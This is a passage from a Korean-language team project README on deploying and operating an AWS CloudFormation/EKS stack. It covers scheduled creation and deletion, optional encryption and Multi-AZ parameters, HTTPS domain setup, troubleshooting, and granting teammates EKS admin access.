**[3조 추가]** 평일 09:05 에 스택을 만들고 `db-setup.sh`·`eks-setup.sh` 를 실행한 뒤, 17:20 에 삭제를 예고하고 17:30 에 지운다. 결과는 메일(SNS)로 알린다. 관리자 계정의 CloudShell 에서 한 번 설치한다.

```bash
bash automation/setup-scheduler.sh    # 자동 생성·삭제 설치
bash automation/setup-autoblock.sh    # 반복 공격 IP 자동 차단 설치
```

오늘 자동 삭제만 건너뛰려면:

```bash
aws ssm put-parameter --name /hannctl/team3/auto-delete --value off --overwrite
```

---

## 보강 항목 켜기 (선택)

**[3조 추가]** 담당 ② 서버·데이터. 아래 네 값의 기본값은 모두 켜짐(`true`)이다. 이미 암호화 없이 만든 스택을 업데이트할 때는 `EnableDbEncryption` 을 `false` 로 유지한다(바꾸면 DB 가 새로 만들어진다).

| 파라미터 | 켜면 | 적용 방법 |
|---|---|---|
| `EnableDbTls` | DB 접속 암호화 강제 | 스택 업데이트 → `bash db-setup.sh` → 웹 서버 교체 |
| `EnableDbEncryption` | RDS 저장 암호화 | **스택을 새로 만들 때만** 선택 |
| `EnableEbsEncryption` | 웹 서버 디스크 암호화 | 스택 업데이트 → 웹 서버 교체 |
| `EnableMultiAz` | 대기 DB 자동 전환 | 스택 업데이트 |

스택을 만들 때 켜려면 1단계 명령에 `--parameters ParameterKey=EnableMultiAz,ParameterValue=true` 처럼 더한다. EKS 허용 IP 도 지정한다면 `--parameters` 하나에 이어서 적는다.

만든 뒤에 바꾸려면 아래 함수를 쓴다(나머지 값은 유지한다).

```bash
setp() {   # 사용법: setp EnableDbTls=true
  local P="" k
  for k in WafMode EksApiAllowedCidrs CertificateArn DomainName HostedZoneId EnableDbTls EnableDbEncryption EnableEbsEncryption EnableMultiAz; do
    if [ "$k" = "${1%%=*}" ]; then P="$P ParameterKey=$k,ParameterValue=${1#*=}"
    else P="$P ParameterKey=$k,UsePreviousValue=true"; fi
  done
  aws cloudformation update-stack --stack-name hannctl-team3 --use-previous-template \
    --capabilities CAPABILITY_NAMED_IAM --parameters $P &&
  aws cloudformation wait stack-update-complete --stack-name hannctl-team3 && echo "적용 완료: $1"
}
```

웹 서버 교체:

```bash
aws autoscaling start-instance-refresh --auto-scaling-group-name hannctl-team3-web-asg
```

### 도메인과 HTTPS 연결

호스팅 영역 `www.travelsafe.click` 과 ACM 인증서(서울 리전)는 스택 밖에 한 번 만들어 두고 지우지 않는다. 1단계의 스택 생성 명령에 아래 값을 더하면 HTTPS 가 켜지고, ALB 를 가리키는 A 레코드가 자동으로 만들어진다. 스택을 지우면 레코드도 삭제된다.

| 파라미터 | 값 |
|---|---|
| `CertificateArn` | 발급된 인증서의 ARN |
| `DomainName` | `www.travelsafe.click` |
| `HostedZoneId` | Route 53 → 호스팅 영역 `www.travelsafe.click` 의 호스팅 영역 ID |

```bash
  --parameters ParameterKey=CertificateArn,ParameterValue=(인증서 ARN) \
               ParameterKey=DomainName,ParameterValue=www.travelsafe.click \
               ParameterKey=HostedZoneId,ParameterValue=(호스팅 영역 ID) \
```

- 같은 이름의 A 레코드를 손으로 만들어 두면 스택 생성이 실패한다. 먼저 삭제한다.
- 스택을 만드는 사용자는 이 호스팅 영역의 레코드를 만들고 지울 권한이 필요하다.
- `HostedZoneId` 를 비우면 A 레코드를 만들지 않는다.

---

## 문제 해결

| 증상 | 해결 |
|---|---|
| `create-stack` 에서 `AlreadyExistsException` | 이미 스택이 있다. 콘솔에서 상태를 확인하고, 실패한 스택이면 `bash cleanup.sh` 후 다시 만든다 |
| 스택이 `ROLLBACK_COMPLETE` | 콘솔 **이벤트** 탭에서 `CREATE_FAILED` 의 사유를 확인한다. 권한 부족이 가장 흔하다(관리자 권한으로 다시 로그인). `bash cleanup.sh` 후 다시 만든다 |
| `eks-setup.sh` 가 "스택 상태가 … 입니다" 로 멈춤 | 1단계가 아직 끝나지 않았다. `CREATE_COMPLETE` 가 된 뒤 다시 실행한다 |
| 메인 화면이 `502` | 웹 서버가 아직 준비 중이다(생성 직후 1~2분). 잠시 뒤 다시 연다 |
| `$ALB` 가 비어 있음, `waflog: command not found` | CloudShell 을 다시 열었다. `cd ~/team3-safetravel && source ~/team3.env` |
| `waflog` 결과가 비어 있음 | WAF 로그는 1분쯤 늦게 쌓인다. 잠시 뒤 다시 실행하거나 `waflog 30` 처럼 시간을 늘린다 |
| 다른 조원이 `kubectl` 을 쓰면 `the server has asked for the client to provide credentials` | 스택을 만든 사람만 클러스터 관리자다. 스택을 만든 사람이 아래 명령으로 조원을 추가한다 |

다른 조원을 EKS 관리자로 추가하기 — 첫 줄의 `(계정번호)` 와 `(조원 IAM 사용자 이름)` 을 실제 값으로 바꿔 붙여 넣는다. 조원은 그 뒤 자기 CloudShell 에서 `aws eks update-kubeconfig --name hannctl-team3-eks --alias hannctl-team3` 을 실행하면 kubectl 이 연결된다.

```bash
ARN=arn:aws:iam::(계정번호):user/(조원 IAM 사용자 이름)
aws eks create-access-entry --cluster-name hannctl-team3-eks --principal-arn $ARN
aws eks associate-access-policy --cluster-name hannctl-team3-eks --principal-arn $ARN \
  --policy-arn arn:aws:eks::aws:cluster-access-policy/AmazonEKSClusterAdminPolicy --access-scope type=cluster
```
